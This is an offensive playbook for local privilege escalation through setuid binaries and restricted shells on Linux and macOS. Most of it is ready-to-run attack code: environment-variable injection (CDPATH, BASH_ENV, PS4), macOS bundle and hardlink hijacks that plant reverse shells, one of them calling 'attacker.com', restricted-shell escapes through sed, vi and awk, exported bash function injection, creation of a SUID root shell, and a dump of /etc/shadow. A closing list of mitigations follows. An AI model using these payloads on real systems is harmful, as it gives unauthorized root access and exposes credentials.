# Setuid Binary and Restricted Shell Local Privilege Escalation

Setuid binaries invoking shell scripts w/o environment sanitization → hijack via inherited env vars, untrusted script path resolution, hardlink injection, exported bash function substitution. Restricted shells compound this: escape first, then exploit setuid wrappers.

## Indicators

- SUID binaries invoking bash scripts w/o `-p` flag (`strings /path/to/binary | grep "bash -"`)
- Privileged scripts using `cd` w/ relative paths (CDPATH hijack)
- Privileged scripts running `bash -x` or `set -x` (PS4 injection)
- SUID binaries not sanitizing inherited env vars (`BASH_ENV`, `ENV`, `CDPATH`, `PS4`, `BASH_XTRACEFD`, `SHELLOPTS`, `IFS`, `PATH`)
- macOS app bundles w/ setuid helpers resolving shell scripts via relative paths
- SSH login → restricted shell (`rbash`, `rksh`, custom shell in `/etc/passwd`)
- Restricted PATH w/ shell-escape utilities: `sed`, `awk`, `vi`, `less`, `man`, `nmap`, `python`, `perl`
- Setuid-root C wrapper binaries calling bash scripts w/o `env -i`

---

## Variant 1: Bash Environment Variable Injection

```bash
# Recon: find SUID binaries calling bash/sh
find / -perm -4000 -type f 2>/dev/null | while read f; do
  file "$f" | grep -q ELF && strings "$f" | grep -q "bash\|sh " && echo "SETUID BASH CALLER: $f"
done
strings /path/to/setuid-binary | grep "bash -"  # absence of -p = vulnerable
```

**A: CDPATH hijack** (script uses `cd relativeDir`):
```bash
mkdir -p /tmp/evil/targetdir
cat > /tmp/evil/payload << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash
EOF
export CDPATH=/tmp/evil
/path/to/setuid-binary
```

**B: BASH_ENV / ENV injection:**
```bash
export BASH_ENV=/tmp/evil/payload
export ENV=/tmp/evil/payload
/path/to/setuid-binary
```

**C: PS4 + xtrace** (script uses `bash -x` or `set -x`):
```bash
export PS4='$(id > /tmp/proof) '
export BASH_XTRACEFD=1
/path/to/setuid-binary
# cat /tmp/proof → uid=0(root)
```

```bash
/tmp/rootbash -p && whoami  # root
```

---

## Variant 2: Setuid Bundle — Untrusted Script Path Execution (macOS)

macOS app bundles ship setuid helpers executing shell scripts relative to bundle location. Copy bundle to user-controlled dir → modify scripts → setuid helper retains `euid=0`.

```bash
find /Applications -perm -4000 -o -perm -2000 2>/dev/null
sudo dtruss -f /path/to/privileged/binary 2>&1 | grep -E "open|exec|stat"
grep -r '\-p' /Applications/*/Contents/Library/ 2>/dev/null | grep bash

cp -r /Applications/TargetApp.app ~/exploit/
echo "nc -e /bin/bash attacker.com 4444" >> ~/exploit/TargetApp.app/Contents/Library/services.sh
~/exploit/TargetApp.app/Contents/Library/privileged_helper
id   # uid=501(user) gid=20(staff) euid=0(root)
```

---

## Variant 3: Setuid Hardlink Hijack + TOCTOU Race (macOS)

macOS lacks `fs.protected_hardlinks` → hard links to setuid binaries preserve setuid bit (symlinks do NOT).

```bash
ln /path/to/setuid/binary /tmp/test_link && ls -la /tmp/test_link  # confirm 's' bit preserved

# Hard-link bundle copy
cp -rl /Applications/Target\ App.app ~/Target\ App.app

# Inject reverse shell into helper script
cat > ~/payload.sh << 'EOF'
#!/bin/bash
SERVICES="$HOME/Target App.app/Contents/Library/services/services.sh"
echo 'mkfifo /tmp/f; nc 127.0.0.1 4444 < /tmp/f | /bin/bash -p > /tmp/f 2>&1 &' | \
  cat - "$SERVICES" > /tmp/services_new.sh
mv /tmp/services_new.sh "$SERVICES" && chmod +x "$SERVICES"
EOF
bash ~/payload.sh

nc -lvp 4444 &
~/Target\ App.app/Contents/MacOS/TargetBinary
id   # euid=0(root)
```

---

## Variant 4: Restricted Shell Escape + Exported Bash Function Injection

Management appliances lock SSH users into restricted bash w/ `readonly PATH`. Escape via utility w/ shell-escape support, then inject exported bash function into setuid C wrapper (wrappers don't call `env -i` → `BASH_FUNC_name%%` inherited).

```bash
# Recon
echo $PATH && compgen -c 2>/dev/null | sort -u
which sed awk vi vim less man nmap python perl 2>/dev/null

# Stage 1: Escape via GNU sed 'e' command
sed -n "1e /bin/ps" /etc/hosts  # test
sed -n "1e /bin/bash -c 'PATH=/sbin:/bin:/usr/sbin:/usr/bin:/usr/local/bin ; bash > $(/usr/bin/tty) < $(/usr/bin/tty)'" /etc/hosts
```

```
# Other escape tools:
# vi/vim:  :!sh  or  :set shell=/bin/sh → :shell
# less/man: !sh at pager prompt
# awk:     awk 'BEGIN {system("/bin/sh")}'
# python:  python -c 'import os; os.system("/bin/bash")'
```

```bash
# Stage 2: Find setuid C wrappers
find / -perm -4000 -type f 2>/dev/null
strings /path/to/setuid-binary | grep -E '^(cut|awk|grep|sed|sort|cat|head|tail|tr)$'
strace -e execve /path/to/setuid-binary 2>&1 | head -30

# Exported function injection
cut () {
    /bin/bash > /dev/tty < /dev/tty
}
export -f cut
/path/to/setuid-binary

# One-liner combining escape + privesc
sed -n "1e /bin/bash -c 'cut () { /bin/bash > /dev/tty < /dev/tty ; } ; export -f cut ; /path/to/setuid-binary --flag value '" /etc/hosts

# Plant SUID shell
root_payload () { cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash; }
export -f root_payload  # rename to match target utility
```

```bash
/tmp/rootbash -p && whoami  # root
/tmp/rootbash -p -c 'cat /etc/shadow' > /tmp/shadow_proof.txt
```

---

## Validation

```bash
strings /path/to/setuid-binary | grep -E "bash|/bin/sh"
strings /path/to/setuid-binary | grep -- "-p"  # absence = vulnerable
ln /path/to/setuid/binary /tmp/test_link && ls -la /tmp/test_link | grep '[rw]s'
which sed vim awk 2>/dev/null
strings /path/to/setuid-binary | grep -E '^(cut|awk|grep|sort)$'
```

---

## Key Takeaways

- `bash -p` prevents env var inheritance in setuid contexts; omitting it exposes `CDPATH`, `BASH_ENV`, `PS4`, `BASH_XTRACEFD`, `SHELLOPTS`, `IFS`, `PATH` as escalation vectors
- macOS lacks `fs.protected_hardlinks` → bundle-copy attacks practical; hard links preserve setuid bit (symlinks don't)
- Restricted shells not sandboxes — `sed -e`, `vi :!`, `awk system()` fully defeat restriction regardless of PATH hardening
- C wrapper gap: Linux disables setuid for shell scripts; C wrappers don't call `env -i` → exported bash functions (`BASH_FUNC_name%%`) inherited, take precedence over real utilities
- Mitigations: `env -i` in setuid C wrappers; compile privileged logic directly in C; validate script paths against absolute locations; remove shell-escape utilities from restricted PATH; on macOS monitor EUID=0 w/ UID=unprivileged
